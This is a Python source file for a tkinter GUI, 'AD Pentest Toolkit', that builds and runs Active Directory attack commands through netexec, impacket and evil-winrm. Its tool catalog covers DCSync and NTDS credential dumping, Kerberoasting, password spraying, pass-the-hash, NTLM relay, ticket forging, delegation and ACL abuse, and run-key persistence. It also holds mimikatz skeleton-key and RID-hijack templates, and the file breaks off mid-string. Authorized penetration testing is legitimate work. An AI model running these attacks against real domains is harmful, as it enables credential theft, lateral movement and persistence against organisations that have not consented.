#!/usr/bin/env python3
"""
adpt.py - Active Directory Pentest Toolkit

A tkinter GUI that orchestrates netexec (nxc), the impacket suite, and
evil-winrm for authorized Active Directory testing. Phase tabs:
Recon, Exploitation, Persistence, BloodHound.

How the tool forms work
-----------------------
Pick a tool from the dropdown and the panel renders a labeled text box
(or checkbox) for each notable parameter - DC IP, SPN, domain SID,
target object, command, etc. Whatever you type is assembled into the
command shown in the editable box below, which is what actually runs.
The editable box is the final say, so you can also paste/edit freely.
Required-looking params are marked with *.

One-shot tools (secretsdump, GetUserSPNs, lookupsid, ticketer, DCSync,
NTDS dump...) stream into the console. Interactive shells (psexec,
wmiexec, smbclient, mssqlclient, evil-winrm, relay/servers) launch in an
external terminal.

Authorized use only. Run against systems you have explicit written
permission to assess.
"""

import os
import re
import shlex
import queue
import shutil
import platform
import threading
import subprocess
from datetime import datetime

import tkinter as tk
from tkinter import ttk, filedialog, scrolledtext, messagebox

ANSI_RE = re.compile(r"\x1b\[[0-9;?]*[ -/]*[@-~]")


def strip_ansi(text: str) -> str:
    return ANSI_RE.sub("", text)


def detect_nxc() -> str:
    for name in ("nxc", "netexec", "crackmapexec"):
        if shutil.which(name):
            return name
    return "nxc"


def F(cli, label, src="", type="text", required=False, default=False):
    """Field spec. cli="" => positional. type text|bool. For text, src is
    the prefilled value (resolved against config or used as literal). For
    bool, default is the initial checkbox state."""
    return {"cli": cli, "label": label, "src": src, "type": type,
            "required": required, "default": default}


class HintEntry(ttk.Entry):
    """Entry that displays greyed sample text when empty and unfocused,
    while keeping its StringVar clean (empty) so the placeholder never
    leaks into built commands. Does NOT use textvariable binding; it syncs
    the var manually so delete/insert of the hint can't pollute it."""

    NORMAL_FG = "#111111"
    HINT_FG = "#9aa0a6"

    def __init__(self, master, var, placeholder, secret=False, **kw):
        super().__init__(master, **kw)
        self._var = var
        self._ph = placeholder
        self._secret = secret
        self._active = False      # True while showing the hint
        self._syncing = False
        self.bind("<FocusIn>", self._focus_in)
        self.bind("<FocusOut>", self._focus_out)
        self.bind("<KeyRelease>", self._key)
        var.trace_add("write", self._var_changed)
        if var.get().strip():
            self._render(var.get(), hint=False)
        else:
            self._render(self._ph, hint=True)

    def _render(self, text, hint):
        self._syncing = True
        self.delete(0, "end")
        self.insert(0, text)
        self.configure(foreground=self.HINT_FG if hint else self.NORMAL_FG)
        if self._secret:
            self.configure(show="" if hint else "*")
        self._active = hint
        self._syncing = False

    def _var_changed(self, *_a):
        if self._syncing:
            return
        v = self._var.get()
        if v.strip():
            self._render(v, hint=False)
        else:
            try:
                focused = self.focus_get() is self
            except Exception:  # noqa: BLE001
                focused = False
            if not focused:
                self._render(self._ph, hint=True)

    def _focus_in(self, _e):
        if self._active:
            self._render("", hint=False)

    def _focus_out(self, _e):
        if not self.get().strip():
            self._syncing = True
            self._var.set("")
            self._syncing = False
            self._render(self._ph, hint=True)

    def _key(self, _e):
        if self._active and self.get() != self._ph:
            self._active = False
            self.configure(foreground=self.NORMAL_FG)
            if self._secret:
                self.configure(show="*")
        self._syncing = True
        self._var.set("" if self._active else self.get())
        self._syncing = False


# ---- netexec recon module sets -------------------------------------- #
DEFAULT_SMB_MODULES = "gpp_password,gpp_autologin,enum_av,enum_dns,maq"
DEFAULT_LDAP_MODULES = "get-desc-users,maq,adcs,ldap-checker"

# ---- impacket suite (exploitation dropdown) ------------------------- #
IMPACKET_TOOLS = [
    "secretsdump", "GetUserSPNs", "GetNPUsers", "GetADUsers", "findDelegation",
    "psexec", "smbexec", "wmiexec", "atexec", "dcomexec",
    "smbclient", "mssqlclient", "mssqlinstance", "wmiquery",
    "lookupsid", "samrdump", "rpcdump", "rpcmap", "netview", "reg", "services",
    "getTGT", "getST", "getPac", "goldenPac", "ticketer", "ticketConverter",
    "describeTicket", "raiseChild", "keylistattack",
    "addcomputer", "rbcd", "dacledit", "owneredit", "changepasswd",
    "ntlmrelayx", "smbserver", "karmaSMB",
    "rdp_check", "DumpNTLMInfo", "machine_role", "getArch",
    "Get-GPPPassword", "wmipersist", "registry-read", "ntfs-read",
    "esentutl", "exchanger", "mqtt_check", "sambaPipe", "ping", "ping6",
]

PERSIST_TOOLS = [
    "ticketer", "DCSync (secretsdump)", "NTDS dump (netexec)",
    "services", "atexec", "wmipersist", "reg (run keys)",
    "dacledit", "owneredit", "addcomputer", "rbcd", "raiseChild",
    "skeleton key (mimikatz)", "RID hijack",
]

INTERACTIVE = {
    "psexec", "smbexec", "wmiexec", "dcomexec",
    "smbclient", "mssqlclient", "wmiquery",
    "ntlmrelayx", "smbserver", "karmaSMB",
}

CONN = F("", "Target user@host *", "conn", required=True)
DOMCRED = F("", "DOMAIN/user:pass *", "domcred", required=True)
HASHES = F("-hashes", "-hashes (LM:NT)", "hashes")
DCIP = F("-dc-ip", "DC IP", "dc_ip")
KFLAG = F("-k", "-k (Kerberos)", type="bool")
NOPASS = F("-no-pass", "-no-pass", type="bool")

# Per-tool parameter catalog. Tools absent here fall back to GENERIC.
CATALOG = {
    # ----- exploitation -----
    "secretsdump": {"interactive": False, "fields": [
        CONN, HASHES, DCIP,
        F("-just-dc", "-just-dc (DCSync)", type="bool"),
        F("-just-dc-ntlm", "-just-dc-ntlm", type="bool"),
        F("-just-dc-user", "-just-dc-user"),
        F("-outputfile", "Output prefix", "ntds_out"), KFLAG, NOPASS]},
    "GetUserSPNs": {"interactive": False, "fields": [
        DOMCRED, F("-dc-ip", "DC IP *", "dc_ip", required=True),
        F("-request", "-request", type="bool", default=True),
        F("-outputfile", "Output file", "kerb_out"), HASHES, KFLAG, NOPASS]},
    "GetNPUsers": {"interactive": False, "fields": [
        DOMCRED, F("-usersfile", "Users file", "userlist"),
        F("-dc-ip", "DC IP *", "dc_ip", required=True),
        F("-no-pass", "-no-pass", type="bool", default=True),
        F("-format", "Format (hashcat/john)", "hashcat"),
        F("-outputfile", "Output file", "asrep_out"),
        F("-request", "-request", type="bool")]},
    "GetADUsers": {"interactive": False, "fields": [
        DOMCRED, F("-all", "-all", type="bool", default=True),
        F("-dc-ip", "DC IP *", "dc_ip", required=True), HASHES]},
    "findDelegation": {"interactive": False, "fields": [DOMCRED, DCIP, HASHES]},
    "psexec": {"interactive": True, "fields": [
        CONN, HASHES, DCIP, KFLAG, NOPASS, F("", "Command (optional)", "")]},
    "smbexec": {"interactive": True, "fields": [CONN, HASHES, DCIP, KFLAG, NOPASS]},
    "wmiexec": {"interactive": True, "fields": [
        CONN, HASHES, DCIP, KFLAG, NOPASS, F("", "Command (optional)", "")]},
    "dcomexec": {"interactive": True, "fields": [
        CONN, HASHES, DCIP, F("-object", "DCOM object (MMC20/...)", "MMC20")]},
    "atexec": {"interactive": False, "fields": [
        CONN, HASHES, DCIP, F("", "Command *", "whoami", required=True)]},
    "smbclient": {"interactive": True, "fields": [CONN, HASHES, DCIP, KFLAG, NOPASS]},
    "mssqlclient": {"interactive": True, "fields": [
        CONN, HASHES, F("-windows-auth", "-windows-auth", type="bool", default=True),
        F("-port", "Port", "1433")]},
    "lookupsid": {"interactive": False, "fields": [CONN, HASHES, DCIP]},
    "samrdump": {"interactive": False, "fields": [CONN, HASHES, DCIP]},
    "rpcdump": {"interactive": False, "fields": [CONN]},
    "getArch": {"interactive": False, "fields": [F("-target", "Target *", "host", required=True)]},
    "DumpNTLMInfo": {"interactive": False, "fields": [CONN]},
    "getTGT": {"interactive": False, "fields": [DOMCRED, DCIP, HASHES, F("-aesKey", "-aesKey")]},
    "getST": {"interactive": False, "fields": [
        DOMCRED, F("-spn", "SPN (cifs/host) *", required=True),
        F("-impersonate", "Impersonate *", "Administrator", required=True),
        DCIP, HASHES, F("-aesKey", "-aesKey")]},
    "ntlmrelayx": {"interactive": True, "fields": [
        F("-t", "Target (smb://host)", ""), F("-tf", "Targets file", ""),
        F("-smb2support", "-smb2support", type="bool", default=True),
        F("-c", "Command", ""), F("-i", "-i (interactive)", type="bool"),
        F("--no-http-server", "--no-http-server", type="bool")]},
    "smbserver": {"interactive": True, "fields": [
        F("", "Share name *", "SHARE", required=True),
        F("", "Share path *", "share_path", required=True),
        F("-smb2support", "-smb2support", type="bool", default=True),
        F("-username", "-username"), F("-password", "-password")]},
    "changepasswd": {"interactive": False, "fields": [
        F("", "DOMAIN/user@host *", "conn", required=True),
        F("-newpass", "New password *", "NewPassw0rd!", required=True), HASHES]},
    "addcomputer": {"interactive": False, "fields": [
        DOMCRED, F("-computer-name", "Computer name", "EVIL$"),
        F("-computer-pass", "Computer pass", "Passw0rd123!"), DCIP, HASHES,
        F("-method", "Method (SAMR/LDAPS)", "SAMR")]},
    "rbcd": {"interactive": False, "fields": [
        DOMCRED, F("-delegate-to", "Delegate-to (VICTIM$) *", required=True),
        F("-delegate-from", "Delegate-from (EVIL$)"),
        F("-action", "Action (read/write/remove/flush)", "read"), DCIP, HASHES]},
    "dacledit": {"interactive": False, "fields": [
        DOMCRED, F("-action", "Action (read/write/remove)", "read"),
        F("-principal", "Principal (grantee)"), F("-target", "Target object"),
        F("-rights", "Rights (FullControl/...)"), DCIP, HASHES]},
    "owneredit": {"interactive": False, "fields": [
        DOMCRED, F("-action", "Action (read/write)", "read"),
        F("-target", "Target object"), F("-new-owner", "New owner"), DCIP, HASHES]},
    "raiseChild": {"interactive": False, "fields": [
        F("", "CHILD/user:pass *", "domcred", required=True),
        F("-target-exec", "-target-exec (parent DC)"), HASHES]},
    "reg": {"interactive": False, "fields": [
        CONN, HASHES, F("", "Action (query/add/save)", "query"),
        F("-keyName", "Key name"), F("-v", "Value name"),
        F("-vt", "Value type (REG_SZ)"), F("-vd", "Value data")]},
    "services": {"interactive": False, "fields": [
        CONN, HASHES, F("", "Action (list/create/start/stop/delete)", "list"),
        F("-name", "Service name"), F("-display", "Display name"),
        F("-path", "Binary path")]},
    "wmipersist": {"interactive": False, "fields": [
        CONN, HASHES, F("", "Action (install/remove)", "install"),
        F("-name", "Filter name *", required=True),
        F("-vbs", "VBS script"), F("-ps", "PowerShell script")]},
    "ticketer": {"interactive": False, "fields": [
        F("", "Username *", "", required=True),
        F("-nthash", "-nthash (krbtgt/svc NT)", "hash_raw"),
        F("-aesKey", "-aesKey"),
        F("-domain", "Domain *", "domain", required=True),
        F("-domain-sid", "Domain SID *", required=True),
        F("-spn", "SPN (silver ticket only)"),
        F("-groups", "-groups (e.g. 512,513)"),
        F("-user-id", "-user-id"), F("-extra-sid", "-extra-sid"),
        F("-dc-ip", "DC IP (for -request)", "dc_ip"),
        F("-request", "-request (real PAC)", type="bool")]},

    # ----- persistence aliases / specials -----
    "DCSync (secretsdump)": {"bin": "secretsdump", "interactive": False, "fields": [
        F("", "user@DC *", "conn", required=True),
        F("-just-dc", "-just-dc", type="bool", default=True),
        F("-just-dc-user", "-just-dc-user (e.g. krbtgt)"),
        F("-outputfile", "Output prefix", "ntds_out"),
        HASHES, DCIP, KFLAG, NOPASS]},
    "NTDS dump (netexec)": {"engine": "nxc", "proto": "smb", "interactive": False, "fields": [
        F("", "Target (DC) *", "dc_ip", required=True),
        F("-u", "User *", "user", required=True),
        F("-p", "Password", "pass"), F("-H", "NT hash", "hash_raw"),
        F("-d", "Domain", "domain"),
        F("--ntds", "--ntds", type="bool", default=True)]},
    "reg (run keys)": {"bin": "reg", "interactive": False, "fields": [
        CONN, HASHES, F("", "Action (add/query)", "add"),
        F("-keyName", "Key (HKLM\\...\\Run)", "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"),
        F("-v", "Value name", "Updater"),
        F("-vt", "Value type", "REG_SZ"),
        F("-vd", "Value data (C:\\evil.exe)")]},
    "skeleton key (mimikatz)": {"engine": "raw", "interactive": False, "template": (
        "# Run on the DC (deliver via psexec/wmiexec/evil-winrm), requires DA/SYSTEM:\n"
        "privilege::debug\n"
        "misc::skeleton\n"
        "# After this, any account authenticates with password: mimikatz")},
    "RID hijack": {"engine": "raw", "interactive": False, "template": (
        "# RID hijack edits HKLM\\SAM (requires SYSTEM on target {host}).\n"
        "# Set a low-priv account's RID to 500 (Administrator). Typical path:\n"
        "#  1) gain SYSTEM (psexec/getsystem)  2) edit SAM\\Domains\\Account\\Users\\<RID>\\F\n"
        "# Deliver via psexec to {host} and use a SAM-edit tool / mimikatz lsadump::sam")},
}

GENERIC = {"interactive": False, "fields": [CONN, HASHES, DCIP, KFLAG, NOPASS]}


# ====================================================================== #
# Reusable tool panel (used by Exploitation and Persistence tabs)
# ====================================================================== #
class ToolPanel:
    def __init__(self, app, parent, tools, title):
        self.app = app
        self.tools = tools
        self.tool = tk.StringVar(value=tools[0])
        self.extra = tk.StringVar()
        self.fields = []      # list of (fdict, var)
        self._loading = False

        box = ttk.LabelFrame(parent, text=title)
        box.pack(fill="both", expand=True, padx=8, pady=6)

        top = ttk.Frame(box); top.pack(fill="x", padx=6, pady=4)
        ttk.Label(top, text="Tool:").pack(side="left")
        combo = ttk.Combobox(top, textvariable=self.tool, width=26, state="readonly",
                             values=tools)
        combo.pack(side="left", padx=4)
        combo.bind("<<ComboboxSelected>>", lambda e: self._rebuild())
        self.tag = ttk.Label(top, text="", foreground="#a55")
        self.tag.pack(side="left", padx=10)

        self.fields_frame = ttk.Frame(box)
        self.fields_frame.pack(fill="x", padx=6, pady=2)

        ex = ttk.Frame(box); ex.pack(fill="x", padx=6, pady=2)
        ttk.Label(ex, text="Extra flags:").pack(side="left")
        e = ttk.Entry(ex, textvariable=self.extra, width=70)
        e.pack(side="left", padx=6)
        self.extra.trace_add("write", lambda *a: self.build_command())

        ttk.Label(box, text="Command (editable - this runs):").pack(anchor="w", padx=6)
        self.cmd = tk.Text(box, height=3, wrap="word", bg="#0d1117", fg="#c9d1d9",
                           insertbackground="#c9d1d9", font=("Menlo", 10))
        self.cmd.pack(fill="x", padx=6, pady=2)

        bar = ttk.Frame(box); bar.pack(fill="x", padx=6, pady=4)
        ttk.Button(bar, text="Rebuild command", command=self.build_command).pack(side="left", padx=4)
        ttk.Button(bar, text="Run (stream)", command=self.run_stream).pack(side="left", padx=4)
        ttk.Button(bar, text="Launch in terminal", command=self.run_terminal).pack(side="left", padx=4)
        ttk.Button(bar, text="Tool help (-h)", command=self.help).pack(side="left", padx=4)

        self._rebuild()

    # -- config-backed default resolution -- #
    def _resolve(self, src):
        a = self.app
        known = {
            "dc_ip": a.dc_ip.get().strip(),
            "domain": a.domain.get().strip(),
            "host": a._exploit_host(),
            "conn": a._imp_conn(),
            "domcred": a._imp_domcreds(),
            "hashes": (":" + a.nt_hash.get().strip()) if a.nt_hash.get().strip() else "",
            "hash_raw": a.nt_hash.get().strip(),
            "user": a.single_user.get().strip(),
            "pass": a.single_pass.get().strip(),
            "userlist": a.userlist.get().strip(),
            "passlist": a.passlist.get().strip(),
            "share_path": a.outdir.get().strip(),
            "kerb_out": a._loot_path("kerberoast.txt"),
            "asrep_out": a._loot_path("asreproast.txt"),
            "ntds_out": a._loot_path("ntds"),
        }
        if src in known:
            return known[src]
        return src or ""

    def _entry(self):
        return CATALOG.get(self.tool.get(), GENERIC)

    def _is_interactive(self):
        return self._entry().get("interactive", self.tool.get() in INTERACTIVE)

    def _rebuild(self):
        for w in self.fields_frame.winfo_children():
            w.destroy()
        self.fields = []
        entry = self._entry()
        self.tag.config(text="(interactive -> terminal)" if self._is_interactive()
                        else "(streams to console)")

        if entry.get("engine") == "raw":
            ttk.Label(self.fields_frame,
                      text="Template technique - edit the command box; deliver to target manually.",
                      foreground="#888").grid(row=0, column=0, sticky="w")
            self.build_command()
            return

        self._loading = True
        r = 0
        for fd in entry["fields"]:
            label = fd["label"]
            if fd["type"] == "bool":
                default = bool(fd["default"])
                if fd["cli"] == "-k":
                    default = default or self.app.use_kerb.get()
                if fd["cli"] == "-no-pass":
                    default = default or self.app.no_pass.get()
                var = tk.BooleanVar(value=default)
                ttk.Checkbutton(self.fields_frame, text=label, variable=var).grid(
                    row=r, column=0, columnspan=2, sticky="w", padx=4, pady=1)
            else:
                var = tk.StringVar(value=self._resolve(fd["src"]))
                ttk.Label(self.fields_frame, text=label).grid(row=r, column=0, sticky="e", padx=4, pady=1)
                ttk.Entry(self.fields_frame, textvariable=var, width=52).grid(
                    row=r, column=1, sticky="w", padx=4, pady=1)
            var.trace_add("write", lambda *a: self.build_command())
            self.fields.append((fd, var))
            r += 1
        self._loading = False
        self.build_command()

    def build_command(self):
        if self._loading:
            return
        entry = self._entry()
        tool = self.tool.get()

        if entry.get("engine") == "raw":
            self._set_cmd(self._resolve_template(entry.get("template", "")))
            return

        if entry.get("engine") == "nxc":
            prefix = [self.app.nxc_bin.get().strip(), entry.get("proto", "smb")]
        else:
            prefix = [self.app._impacket_bin(entry.get("bin", tool))]

        pos, flags = [], []
        for fd, var in self.fields:
            if fd["type"] == "bool":
                if var.get():
                    flags.append(fd["cli"])
            else:
                v = var.get().strip()
                if not v:
                    continue
                if fd["cli"]:
                    flags += [fd["cli"], v]
                else:
                    pos.append(v)
        argv = prefix + pos + flags
        cmd = " ".join(shlex.quote(a) for a in argv)
        if self.extra.get().strip():
            cmd += " " + self.extra.get().strip()
        self._set_cmd(cmd)

    def _resolve_template(self, t):
        a = self.app
        try:
            return t.format(dc_ip=a.dc_ip.get().strip(), domain=a.domain.get().strip(),
                            host=a._exploit_host(), user=a.single_user.get().strip(),
                            hash=a.nt_hash.get().strip(), outdir=a.outdir.get().strip())
        except (KeyError, IndexError):
            return t

    def _set_cmd(self, text):
        self.cmd.delete("1.0", "end")
        self.cmd.insert("1.0", text)

    def _cmd_text(self):
        return self.cmd.get("1.0", "end").strip()

    def run_stream(self):
        cmd = self._cmd_text()
        if not cmd or cmd.startswith("#"):
            messagebox.showinfo("Nothing to run", "No runnable command (template only).")
            return
        if self._is_interactive() and not messagebox.askyesno(
                "Interactive tool",
                "This opens an interactive shell/server and won't be usable in the "
                "read-only console. Run anyway? (Use 'Launch in terminal' instead.)"):
            return
        try:
            argv = shlex.split(cmd)
        except ValueError as e:
            messagebox.showerror("Parse error", str(e)); return
        self.app._run_jobs([{"label": self.tool.get(), "argv": argv}])

    def run_terminal(self):
        cmd = self._cmd_text()
        if cmd and not cmd.startswith("#"):
            self.app._launch_terminal(cmd, title=re.sub(r"\W+", "_", self.tool.get()))
        else:
            messagebox.showinfo("Template only", "This entry is a manual technique note.")

    def help(self):
        entry = self._entry()
        if entry.get("engine") == "raw":
            return
        if entry.get("engine") == "nxc":
            argv = [self.app.nxc_bin.get().strip(), entry.get("proto", "smb"), "-h"]
        else:
            argv = [self.app._impacket_bin(entry.get("bin", self.tool.get())), "-h"]
        self.app._run_jobs([{"label": f"{self.tool.get()} -h", "argv": argv}])


# ====================================================================== #
# Main application
# ====================================================================== #
class ADPentestToolkit:
    def __init__(self, root: tk.Tk):
        self.root = root
        self.root.title("AD Pentest Toolkit")
        self.root.geometry("1220x1040")
        self.root.minsize(960, 640)

        # shared config
        self.nxc_bin = tk.StringVar(value=detect_nxc())
        self.target_ip = tk.StringVar()
        self.dc_ip = tk.StringVar()
        self.domain = tk.StringVar()
        self.single_user = tk.StringVar()
        self.single_pass = tk.StringVar()
        self.nt_hash = tk.StringVar()
        self.userlist = tk.StringVar()
        self.passlist = tk.StringVar()
        self.use_kerb = tk.BooleanVar(value=False)
        self.no_pass = tk.BooleanVar(value=False)
        self.outdir = tk.StringVar(value=os.path.join(os.getcwd(), "adpt_loot"))
        self.term_cmd = tk.StringVar()

        # recon
        self.chk = {}
        self.nxc_extra = tk.StringVar()
        self.smb_modules = tk.StringVar(value=DEFAULT_SMB_MODULES)
        self.ldap_modules = tk.StringVar(value=DEFAULT_LDAP_MODULES)
        self.module_name = tk.StringVar()
        self.module_proto = tk.StringVar(value="smb")
        self.paired_spray = tk.BooleanVar(value=False)

        # exploit single host (impacket/evil-winrm)
        self.exploit_host = tk.StringVar()
        # evil-winrm
        self.ew_host = tk.StringVar(); self.ew_user = tk.StringVar()
        self.ew_pass = tk.StringVar(); self.ew_hash = tk.StringVar()
        self.ew_ssl = tk.BooleanVar(value=False)
        self.ew_scripts = tk.StringVar(); self.ew_exes = tk.StringVar()
        self.ew_extra = tk.StringVar()
        # bloodhound
        self.bh_collect = tk.StringVar(value="All")

        # job runner
        self._q: queue.Queue = queue.Queue()
        self._stop = threading.Event()
        self._current = None
        self._logfile = None
        self._running = False

        self._build_config_panel()
        self.main_paned = ttk.PanedWindow(self.root, orient="vertical")
        self.main_paned.pack(fill="both", expand=True, padx=8, pady=4)
        self._build_tabs()
        self._build_console()
        self.root.after(100, self._poll)
        self.root.after(300, self._init_sash)

    # ---------------- config panel ---------------- #
    def _build_config_panel(self):
        f = ttk.LabelFrame(self.root, text="Target & Credentials (shared)")
        f.pack(fill="x", padx=8, pady=6)

        def entry(parent, label, var, r, w=34, browse=None, show=None, ph=None, secret=False):
            ttk.Label(parent, text=label).grid(row=r, column=0, sticky="w", padx=4, pady=2)
            if ph:
                e = HintEntry(parent, var, ph, secret=secret, width=w)
            else:
                e = ttk.Entry(parent, textvariable=var, width=w, show=show)
            e.grid(row=r, column=1, sticky="w", padx=4, pady=2)
            if browse == "file":
                ttk.Button(parent, text="...", width=3, command=lambda v=var: self._pick_file(v)).grid(row=r, column=2, padx=2)
            elif browse == "dir":
                ttk.Button(parent, text="...", width=3, command=lambda v=var: self._pick_dir(v)).grid(row=r, column=2, padx=2)

        left = ttk.Frame(f); left.grid(row=0, column=0, sticky="nw", padx=6, pady=2)
        entry(left, "Target / CIDR / file", self.target_ip, 0, browse="file",
              ph="10.10.10.15  |  10.10.10.0/24  |  targets.txt")
        entry(left, "DC IP", self.dc_ip, 1, ph="10.10.10.10")
        entry(left, "Domain", self.domain, 2, ph="corp.local")
        entry(left, "netexec bin", self.nxc_bin, 3)

        mid = ttk.Frame(f); mid.grid(row=0, column=1, sticky="nw", padx=14, pady=2)
        entry(mid, "Single user", self.single_user, 0, ph="administrator")
        entry(mid, "Single pass", self.single_pass, 1, secret=True, ph="Password123!")
        entry(mid, "NT hash (PtH)", self.nt_hash, 2,
              ph="31d6...  or  aad3b435...:31d6cfe0...")
        ttk.Checkbutton(mid, text="Kerberos (-k)", variable=self.use_kerb).grid(row=3, column=0, sticky="w", padx=4)
        ttk.Checkbutton(mid, text="-no-pass", variable=self.no_pass).grid(row=3, column=1, sticky="w")

        right = ttk.Frame(f); right.grid(row=0, column=2, sticky="nw", padx=14, pady=2)
        entry(right, "User list", self.userlist, 0, browse="file", ph="/path/to/users.txt")
        entry(right, "Password list", self.passlist, 1, browse="file", ph="/path/to/passwords.txt")
        entry(right, "Output dir", self.outdir, 2, browse="dir")
        entry(right, "Terminal cmd (opt)", self.term_cmd, 3, ph="gnome-terminal -- bash {script}")

    def _pick_file(self, var):
        p = filedialog.askopenfilename()
        if p:
            var.set(p)

    def _pick_dir(self, var):
        p = filedialog.askdirectory()
        if p:
            var.set(p)

    # ---------------- tabs ---------------- #
    def _build_tabs(self):
        nb_holder = ttk.Frame(self.main_paned)
        self.nb = ttk.Notebook(nb_holder)
        self.nb.pack(fill="both", expand=True)
        self.main_paned.add(nb_holder, weight=3)
        self.recon_tab = ttk.Frame(self.nb)
        self.exploit_tab = ttk.Frame(self.nb)
        self.persist_tab = ttk.Frame(self.nb)
        self.bh_tab = ttk.Frame(self.nb)
        self.nb.add(self.recon_tab, text="  Recon  ")
        self.nb.add(self.exploit_tab, text="  Exploitation  ")
        self.nb.add(self.persist_tab, text="  Persistence  ")
        self.nb.add(self.bh_tab, text="  BloodHound  ")
        self._build_recon_tab()
        self._build_exploit_tab()
        self._build_persist_tab()
        self._build_bloodhound_tab()

    # ---- recon ---- #
    def _build_recon_tab(self):
        tab = self.recon_tab
        cols = ttk.Frame(tab); cols.pack(fill="x", padx=8, pady=6)

        def add_check(parent, key, label, default=False):
            v = tk.BooleanVar(value=default)
            self.chk[key] = v
            ttk.Checkbutton(parent, text=label, variable=v).pack(anchor="w")

        smb = ttk.LabelFrame(cols, text="SMB"); smb.grid(row=0, column=0, sticky="nw", padx=6, pady=4)
        add_check(smb, "smb_null", "Null session info", True)
        add_check(smb, "smb_guest", "Guest check", True)
        add_check(smb, "smb_users", "Users (--users)", True)
        add_check(smb, "smb_groups", "Groups (--groups)")
        add_check(smb, "smb_shares", "Shares (--shares)", True)
        add_check(smb, "smb_rid", "RID brute (--rid-brute)", True)
        add_check(smb, "smb_passpol", "Password policy (--pass-pol)", True)
        add_check(smb, "smb_loggedon", "Logged-on (--loggedon-users)")
        add_check(smb, "smb_sessions", "Sessions (--sessions)")

        ldap = ttk.LabelFrame(cols, text="LDAP"); ldap.grid(row=0, column=1, sticky="nw", padx=6, pady=4)
        add_check(ldap, "ldap_users", "Users (--users)")
        add_check(ldap, "ldap_groups", "Groups (--groups)")
        add_check(ldap, "ldap_asrep", "AS-REP (--asreproast)")
        add_check(ldap, "ldap_kerb", "Kerberoast (--kerberoast)")
        add_check(ldap, "ldap_nopreauth", "Pwd not required")
        add_check(ldap, "ldap_deleg", "Trusted for delegation")
        add_check(ldap, "ldap_admincount", "adminCount=1")

        ftp = ttk.LabelFrame(cols, text="FTP"); ftp.grid(row=0, column=2, sticky="nw", padx=6, pady=4)
        add_check(ftp, "ftp_anon", "Anonymous", True)
        add_check(ftp, "ftp_guest", "Guest", True)
        add_check(ftp, "ftp_creds", "Supplied creds")

        extra = ttk.LabelFrame(cols, text="Spray & modules"); extra.grid(row=0, column=3, sticky="nw", padx=6, pady=4)
        add_check(extra, "spray", "Password spray (SMB)")
        ttk.Checkbutton(extra, text="Paired (--no-bruteforce)", variable=self.paired_spray).pack(anchor="w")
        add_check(extra, "mod_smb_set", "SMB module set")
        add_check(extra, "mod_ldap_set", "LDAP module set")
        ttk.Label(extra, text="SMB modules:").pack(anchor="w", pady=(4, 0))
        ttk.Entry(extra, textvariable=self.smb_modules, width=26).pack(anchor="w")
        ttk.Label(extra, text="LDAP modules:").pack(anchor="w")
        ttk.Entry(extra, textvariable=self.ldap_modules, width=26).pack(anchor="w")
        adhoc = ttk.Frame(extra); adhoc.pack(anchor="w", pady=(4, 0))
        ttk.Label(adhoc, text="Module:").grid(row=0, column=0)
        ttk.Combobox(adhoc, textvariable=self.module_proto, width=6, state="readonly",
                     values=["smb", "ldap", "mssql", "winrm", "ssh", "ftp", "wmi"]).grid(row=0, column=1, padx=2)
        ttk.Entry(adhoc, textvariable=self.module_name, width=14).grid(row=0, column=2, padx=2)

        pt = ttk.Frame(tab); pt.pack(fill="x", padx=10, pady=(0, 4))
        ttk.Label(pt, text="Extra netexec flags (all nxc cmds):").pack(side="left")
        ttk.Entry(pt, textvariable=self.nxc_extra, width=66).pack(side="left", padx=6)

        bar = ttk.Frame(tab); bar.pack(fill="x", padx=8, pady=6)
        self.run_btn = ttk.Button(bar, text="Run selected recon", command=self._run_recon)
        self.run_btn.pack(side="left", padx=4)
        ttk.Button(bar, text="List SMB modules",
                   command=lambda: self._run_jobs([self._list_modules_job("smb")])).pack(side="left", padx=4)
        ttk.Button(bar, text="List LDAP modules",
                   command=lambda: self._run_jobs([self._list_modules_job("ldap")])).pack(side="left", padx=4)
        ttk.Button(bar, text="Run ad-hoc module", command=self._run_adhoc_module).pack(side="left", padx=4)
        self.stop_btn = ttk.Button(bar, text="Stop", command=self._stop_jobs, state="disabled")
        self.stop_btn.pack(side="left", padx=4)

    # ---- exploitation ---- #
    def _build_exploit_tab(self):
        tab = self.exploit_tab
        hb = ttk.Frame(tab); hb.pack(fill="x", padx=10, pady=(8, 0))
        ttk.Label(hb, text="Single target host (impacket / evil-winrm):").pack(side="left")
        ttk.Entry(hb, textvariable=self.exploit_host, width=22).pack(side="left", padx=6)

        self.exploit_panel = ToolPanel(self, tab, IMPACKET_TOOLS, "impacket suite")

        ew = ttk.LabelFrame(tab, text="evil-winrm"); ew.pack(fill="x", padx=8, pady=6)
        g = ttk.Frame(ew); g.pack(fill="x", padx=6, pady=4)

        def ewrow(label, var, r, c, w=16, show=None):
            ttk.Label(g, text=label).grid(row=r, column=c, sticky="e", padx=3, pady=2)
            ttk.Entry(g, textvariable=var, width=w, show=show).grid(row=r, column=c + 1, sticky="w", padx=3)

        ewrow("Host", self.ew_host, 0, 0); ewrow("User", self.ew_user, 0, 2)
        ewrow("Pass", self.ew_pass, 0, 4, show="*"); ewrow("Hash", self.ew_hash, 1, 0)
        ttk.Checkbutton(g, text="SSL (-S)", variable=self.ew_ssl).grid(row=1, column=2, sticky="w", padx=3)
        ewrow("Scripts dir", self.ew_scripts, 1, 4); ewrow("Exe dir", self.ew_exes, 2, 0)
        ewrow("Extra args", self.ew_extra, 2, 2, w=36)
        ttk.Label(ew, text="Command (editable):").pack(anchor="w", padx=6)
        self.ew_cmd = tk.Text(ew, height=2, wrap="word", bg="#0d1117", fg="#c9d1d9",
                              insertbackground="#c9d1d9", font=("Menlo", 10))
        self.ew_cmd.pack(fill="x", padx=6, pady=2)
        ewbar = ttk.Frame(ew); ewbar.pack(fill="x", padx=6, pady=4)
        ttk.Button(ewbar, text="Build command", command=self._build_evilwinrm_cmd).pack(side="left", padx=4)
        ttk.Button(ewbar, text="Launch in terminal", command=self._run_evilwinrm).pack(side="left", padx=4)

    # ---- persistence ---- #
    def _build_persist_tab(self):
        self.persist_panel = ToolPanel(self, self.persist_tab, PERSIST_TOOLS,
                                       "Persistence techniques")

    # ---- bloodhound ---- #
    def _build_bloodhound_tab(self):
        tab = self.bh_tab
        info = ttk.LabelFrame(tab, text="Installation"); info.pack(fill="x", padx=8, pady=6)
        ttk.Label(info, wraplength=1050, foreground="#666",
                  text="Check / install the bloodhound-python ingestor (pipx or pip), "
                       "BloodHound CE (Docker), or the apt package + neo4j. Installs that "
